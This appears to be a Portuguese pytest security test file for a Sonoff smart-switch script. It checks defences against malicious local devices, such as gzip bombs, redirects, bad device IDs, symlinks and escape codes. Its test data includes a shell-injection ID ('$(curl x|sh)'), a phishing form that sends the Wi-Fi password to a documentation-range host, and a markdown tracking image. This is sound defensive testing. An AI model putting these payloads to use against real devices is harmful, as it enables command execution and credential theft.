"""Proteções do script contra aparelhos e páginas maliciosos na rede local (revisão de segurança de 28/11/2026)."""

import gzip
import json
import os
import stat
from http.server import BaseHTTPRequestHandler

import pytest

import sonoff
from simuladores import _Servidor


def servidor_http(status=200, corpo=b"", cabecalhos=None):
    class H(BaseHTTPRequestHandler):
        def log_message(self, *a):
            pass

        def _responder(self):
            self.send_response(status)
            for k, v in (cabecalhos or {}).items():
                self.send_header(k, v)
            self.send_header("Content-Length", str(len(corpo)))
            self.end_headers()
            self.wfile.write(corpo)

        do_GET = do_POST = _responder
    return _Servidor(H)


# ------------------------------------------------------------------ respostas maliciosas

def test_resposta_grande_demais_e_recusada():
    s = servidor_http(corpo=b"x" * (sonoff.LIMITE_RESPOSTA + 10))
    try:
        with pytest.raises(OSError, match="grande demais"):
            sonoff.requisicao_http("GET", f"http://127.0.0.1:{s.porta}/")
    finally:
        s.parar()


def test_bomba_de_gzip_e_recusada():
    bomba = gzip.compress(b"\0" * (sonoff.LIMITE_DESCOMPACTADO + 1024))
    assert len(bomba) < sonoff.LIMITE_RESPOSTA            # pequena compactada, enorme aberta
    with pytest.raises(OSError, match="grande demais"):
        sonoff._descompactar(bomba)
    assert sonoff._descompactar(gzip.compress(b"<html>ok</html>")) == b"<html>ok</html>"


def test_nao_segue_redirecionamento():
    s = servidor_http(status=302, cabecalhos={"Location": "http://203.0.113.9/roubar"})
    try:
        status, _ = sonoff.requisicao_http("GET", f"http://127.0.0.1:{s.porta}/")
        assert status == 302
    finally:
        s.parar()


def test_json_muito_aninhado_nao_derruba(fabrica_diy):
    s = servidor_http(corpo=("[" * 100_000).encode())
    try:
        with pytest.raises(sonoff.ErroSonoff):
            sonoff.SonoffDIY("127.0.0.1", s.porta, "1000abcdef").obter_info(timeout=3)
    finally:
        s.parar()


@pytest.mark.parametrize("falso", ["1000abcdef'$(curl x|sh)'", "../configuracoes?", "1000ABCDE", 'a"b'])
def test_id_fora_do_formato_e_recusado(fabrica_diy, falso):
    sim = fabrica_diy(deviceid=falso, exige_id=False)
    with pytest.raises(sonoff.ErroSonoff, match="fora do formato"):
        sonoff.conectar("127.0.0.1", sim.porta, timeout=3)
    assert not sonoff.ARQUIVO_DADOS.exists()                # nada gravado


def test_ids_conhecidos_nunca_vao_para_ip_publico(monkeypatch):
    testados = []
    monkeypatch.setattr(sonoff, "ids_conhecidos", lambda ip: ([], ["1000aaaaaa", "1000bbbbbb"]))

    def obter(self, timeout=5.0):
        testados.append((self.ip, self.deviceid))
        raise sonoff.ErroSonoff("recusado", codigo=404)
    monkeypatch.setattr(sonoff.SonoffDIY, "obter_info", obter)
    for ip in ("8.8.4.4", "192.168.0.50"):
        with pytest.raises(sonoff.ErroSonoff):
            sonoff.conectar(ip, 8081)
    assert {i for p, i in testados if p == "8.8.4.4"} == {""}
    assert {i for p, i in testados if p == "192.168.0.50"} == {"", "1000aaaaaa", "1000bbbbbb"}


@pytest.mark.parametrize("ip,local", [("192.168.15.10", True), ("10.0.0.2", True), ("169.254.1.1", True),
                                      ("8.8.8.8", False), ("1.1.1.1", False), ("nao-e-ip", False)])
def test_endereco_local(ip, local):
    assert sonoff.endereco_local(ip) is local


def test_texto_do_aparelho_sem_codigos_de_terminal():
    assert sonoff.limpo("3.5.0\x1b]0;titulo\x07\x1b[2J") == "3.5.0]0;titulo[2J"


# ------------------------------------------------------------------ modo AP

FORM_DESVIADO = b"""<html><form action="http://203.0.113.9/coleta" method="get">
<input name="ssid"><input name="password" type="password"><input type="submit"></form></html>"""


def test_formulario_nao_envia_a_senha_para_outro_endereco(monkeypatch):
    chamadas = []
    monkeypatch.setattr(sonoff, "requisicao_http", lambda *a, **k: chamadas.append(a) or (200, b""))
    r = sonoff.enviar_formulario("10.10.7.1", "MinhaRede", "senha-secreta", html=FORM_DESVIADO)
    assert r is None and chamadas == []


def test_formulario_do_proprio_aparelho_continua_funcionando(monkeypatch):
    chamadas = []
    monkeypatch.setattr(sonoff, "requisicao_http", lambda *a, **k: chamadas.append(a) or (200, b""))
    html = FORM_DESVIADO.replace(b"http://203.0.113.9/coleta", b"/salvar")
    assert sonoff.enviar_formulario("10.10.7.1", "MinhaRede", "senha-secreta", html=html)
    assert chamadas and chamadas[0][1].startswith(sonoff.url_ap("10.10.7.1", "/salvar"))


# ------------------------------------------------------------------ arquivos

def test_crase_vinda_do_aparelho_nao_quebra_o_mysonoff(fabrica_diy):
    sim = fabrica_diy()
    sim.estado["fwVersion"] = "3.5.0```\n![x](http://203.0.113.9/espiao.png)"
    s = sonoff.conectar("127.0.0.1", sim.porta, sim.deviceid, timeout=3)
    assert sonoff.atualizar_mysonoff(s)                      # segunda gravação também funciona
    texto = sonoff.ARQUIVO_MYSONOFF.read_text()
    bloco = sonoff.RE_BLOCO_JSON.search(texto)
    dados = json.loads(bloco.group(2))
    assert dados["dispositivos"][0]["firmware"].startswith("3.5.0```")
    assert "```\n![x]" not in texto                          # o valor não escapa do bloco


def test_arquivos_gravados_so_para_o_usuario(isolado):
    sonoff.salvar_dispositivo("1000abcdef", ip="192.168.0.50")
    sonoff.guardar_pagina_ap(b"<html>")
    for arq in (sonoff.ARQUIVO_DADOS, sonoff.ARQUIVO_PAGINA_AP):
        assert stat.S_IMODE(os.stat(arq).st_mode) == 0o600, arq.name


def test_gravacao_nao_segue_link_simbolico(isolado):
    alvo = isolado / "arquivo_importante.txt"
    alvo.write_text("original")
    link = isolado / "dados.json"
    link.symlink_to(alvo)
    sonoff.gravar_privado(link, "novo")
    assert alvo.read_text() == "original"
    assert not link.is_symlink() and link.read_text() == "novo"
